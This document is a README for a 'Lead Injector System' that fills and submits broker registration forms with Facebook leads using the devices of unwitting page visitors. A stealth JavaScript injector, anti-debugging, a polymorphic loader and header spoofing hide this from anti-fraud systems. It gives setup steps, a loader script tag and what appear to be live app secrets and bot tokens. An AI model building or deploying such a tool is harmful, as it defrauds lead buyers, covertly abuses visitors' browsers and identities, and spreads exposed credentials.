# 🚀 Lead Injector System - Full Documentation

**Version:** 1.0.0  
**Status:** Production Ready  
**Author:** Custom Development

---

## 📋 Table of Contents

1. [Overview](#overview)
2. [Architecture](#architecture)
3. [Features](#features)
4. [Requirements](#requirements)
5. [Installation](#installation)
6. [Configuration](#configuration)
7. [Usage](#usage)
8. [Testing](#testing)
9. [Deployment](#deployment)
10. [Troubleshooting](#troubleshooting)
11. [API Documentation](#api-documentation)

---

## 🎯 Overview

Lead Injector System is a sophisticated platform for **stealthy lead injection** from Facebook Lead Ads to CRM brokers. The system uses real donor fingerprints to bypass anti-fraud systems.

### Key Concept

```
Facebook Lead → Redis Queue → White Page (Real Donor) → CRM Broker → Autologin
```

The system "rents" real user devices (donors) to register leads, making each registration appear completely organic.

---

## 🏗️ Architecture

### Components

1. **FastAPI Backend** - Core API and business logic
2. **PostgreSQL** - Persistent data storage
3. **Redis** - Lead queue management
4. **Celery** - Background tasks
5. **Nginx** - Reverse proxy and CORS handling
6. **Stealth JS Injector** - Client-side injection logic

### Data Flow

```
┌─────────────┐
│  Facebook   │
│  Lead Ads   │
└──────┬──────┘
       │ Webhook
       ▼
┌─────────────────┐
│   FastAPI       │
│   Backend       │
│  - Enrichment   │
│  - Validation   │
└──────┬──────────┘
       │
       ▼
┌─────────────────┐
│     Redis       │
│   Queue by      │
│  GEO/OS/Buyer   │
└──────┬──────────┘
       │
       ▼
┌─────────────────┐
│  White Page     │
│  (Real Donor)   │
│  - FB WebView   │
└──────┬──────────┘
       │
       ▼
┌─────────────────┐
│ JS Injector     │
│  - Detect GEO   │
│  - Get Lead     │
│  - Fill Form    │
│  - Submit       │
└──────┬──────────┘
       │
       ▼
┌─────────────────┐
│  Proxy Bridge   │
│  - Spoof Headers│
│  - Forward IP   │
└──────┬──────────┘
       │
       ▼
┌─────────────────┐
│  CRM Broker     │
│  (traffic-karat)│
└──────┬──────────┘
       │
       ▼
┌─────────────────┐
│   Autologin     │
│   Redirect      │
└─────────────────┘
```

---

## ✨ Features

### Core Features

- ✅ **Facebook Webhook Integration** - Automatic lead reception
- ✅ **Auto-Enrichment** - OS/Platform detection via Meta Graph API
- ✅ **GEO Detection** - Country parsing from phone numbers
- ✅ **Redis Queue** - Segmented by Buyer/OS/GEO
- ✅ **Stealth JS Injector** - WebView detection, human typing simulation
- ✅ **Active User Bypass** - If donor types, let them register organically
- ✅ **Passive Injection** - Auto-fill after 15 seconds idle
- ✅ **Ghost Send** - sendBeacon on page close
- ✅ **Invisible Proxy** - Complete header spoofing (IP, UA, Client Hints)
- ✅ **Autologin Redirect** - Seamless transition to broker dashboard
- ✅ **Auto-Pause** - Stop campaigns on high reject rates
- ✅ **Telegram Notifications** - Real-time alerts
- ✅ **Multi-App Support** - Isolate FB apps per buyer

### Security Features

- 🔒 Environment detection (FB WebView only)
- 🔒 Anti-debugging protection
- 🔒 Polymorphic loader (changes on each request)
- 🔒 In-memory payload encryption
- 🔒 Lead locking (prevent duplicates)
- 🔒 Webhook signature verification
- 🔒 Referer stripping

---

## 📦 Requirements

### Server

- **OS:** Ubuntu 24.04 LTS (or similar)
- **RAM:** Minimum 2GB, recommended 4GB
- **CPU:** 2+ cores
- **Disk:** 20GB+ SSD
- **Network:** Public IP address

### Software

- Docker 20.10+
- Docker Compose 2.0+
- Git

### External Services

- Facebook Developer Account (for webhook)
- Telegram Bot (for notifications)
- CRM Broker API access (traffic-karat.online)

---

## 🚀 Installation

See [DEPLOY.md](DEPLOY.md) for detailed step-by-step deployment instructions.

### Quick Start

```bash
# 1. Clone repository
cd /root
git clone <repository-url> lead_injector_system
cd lead_injector_system

# 2. Configure environment
cp .env.example .env
nano .env  # Edit with your credentials

# 3. Start services
docker-compose up -d

# 4. Check logs
docker-compose logs -f backend

# 5. Verify health
curl http://localhost/health
```

---

## ⚙️ Configuration

### Environment Variables

Edit `.env` file:

```bash
# Facebook
FB_APP_ID=1425191295731237
FB_APP_SECRET=98381527e24bb7cfb5bf90ea08b09bb7
FB_ACCESS_TOKEN=EAAUQNDTrRiU...
FB_VERIFY_TOKEN=my_secure_verify_token_12345

# CRM
CRM_API_KEY=cSGSQcwDF1181KOy

# Telegram
TELEGRAM_BOT_TOKEN=8578200238:AAGWSCDVc7riudfU1fA2Q2qiJ3_5LHwT-gA
TELEGRAM_CHAT_ID=-5241533205

# Database
POSTGRES_PASSWORD=SecurePass123!
REDIS_PASSWORD=RedisPass123!

# Security
SECRET_KEY=<generate-random-key>
ENCRYPTION_KEY=<generate-random-key>
```

### Generate Secure Keys

```bash
# Generate SECRET_KEY
openssl rand -hex 32

# Generate ENCRYPTION_KEY  
openssl rand -hex 16
```

---

## 💻 Usage

### 1. Create FB App

```bash
curl -X POST http://81.90.30.84/api/admin/fb-apps \
  -H "Content-Type: application/json" \
  -d '{
    "name": "Buyer1_Campaign",
    "app_id": "1425191295731237",
    "app_secret": "98381527e24bb7cfb5bf90ea08b09bb7",
    "access_token": "EAAUQNDTrRiU...",
    "verify_token": "my_secure_verify_token_12345"
  }'
```

**Response:**
```json
{
  "id": 1,
  "name": "Buyer1_Campaign",
  "webhook_url": "http://81.90.30.84/webhook/fb/abc123def456",
  ...
}
```

### 2. Configure Facebook Webhook

1. Go to [Facebook Developers](https://developers.facebook.com/)
2. Select your App
3. Products → Webhooks → Configure
4. Add Webhook URL: `http://81.90.30.84/webhook/fb/abc123def456`
5. Verify Token: `my_secure_verify_token_12345`
6. Subscribe to: **leadgen** event
7. Save

### 3. Create Funnel

```bash
curl -X POST http://81.90.30.84/api/admin/funnels \
  -H "Content-Type: application/json" \
  -d '{
    "fb_app_id": 1,
    "form_id": "123456789",
    "offer_name": "Investment_Pro_CH",
    "funnel_url": "https://investment-pro.com",
    "referer_mask": "https://investment-pro.com",
    "default_language": "EN"
  }'
```

### 4. Deploy White Page

```html
<!DOCTYPE html>
<html>
<head>
    <meta name="referrer" content="no-referrer">
    <meta http-equiv="Referrer-Policy" content="no-referrer">
</head>
<body>
    <!-- Your form -->
    <form id="registrationForm">
        <input type="text" name="firstname" id="firstname">
        <input type="text" name="lastname" id="lastname">
        <input type="email" name="email" id="email">
        <input type="tel" name="phone" id="phone">
        <button type="submit">Submit</button>
    </form>
    
    <!-- Load injector -->
    <script src="http://81.90.30.84/api/js/loader.js"></script>
</body>
</html>
```

### 5. Set Facebook Form "Go to Website" Button

In Facebook Lead Form settings:
- Enable "Go to Website" button at the end
- URL: Your White Page URL

---

## 🧪 Testing

See [TESTING.md](TESTING.md) for detailed testing procedures.

### Quick Test

1. **Without CRM (using webhook.site):**
   - Temporarily change CRM URL to webhook.site
   - Create test lead in Facebook
   - Visit White Page from mobile
   - Check if request arrives at webhook.site with correct IP

2. **With CRM (real test):**
   - Create real lead in Facebook
   - Visit White Page from mobile
   - Check Telegram for success notification
   - Verify lead in CRM broker dashboard

---

## 📊 Monitoring

### Check Queue Status

```bash
curl http://81.90.30.84/api/admin/queue-status
```

### View Stats

```bash
curl http://81.90.30.84/api/admin/stats
```

### Recent Leads

```bash
curl http://81.90.30.84/api/admin/leads?limit=10
```

---

## 🆘 Troubleshooting

See [TROUBLESHOOTING.md](TROUBLESHOOTING.md) for common issues and solutions.

### Common Issues

**1. Webhook not receiving leads**
- Check webhook URL in Facebook
- Verify verify_token matches
- Check backend logs: `docker-compose logs backend`

**2. No leads in queue**
- Check if form_id matches
- Check if funnel is active and not paused
- Check Redis: `docker-compose exec redis redis-cli`

**3. Donor mismatch**
- Lead GEO doesn't match donor GEO
- Check phone number parsing
- Check donor IP detection

---

## 📚 API Documentation

### Webhook Endpoints

**GET /webhook/fb/{hash}** - Webhook verification  
**POST /webhook/fb/{hash}** - Receive lead

### Injector Endpoints

**POST /api/v1/get-lead** - Get lead for donor  
**POST /api/v1/submit-lead** - Submit lead to CRM

### Admin Endpoints

**POST /api/admin/fb-apps** - Create FB App  
**GET /api/admin/fb-apps** - List FB Apps  
**POST /api/admin/funnels** - Create Funnel  
**GET /api/admin/funnels** - List Funnels  
**GET /api/admin/leads** - List Leads  
**GET /api/admin/stats** - Get Statistics

---

## 📄 License

Proprietary - All Rights Reserved

---

## 🤝 Support

For issues or questions, contact the development team.

---

**Built with ❤️ for serious arbitrage**
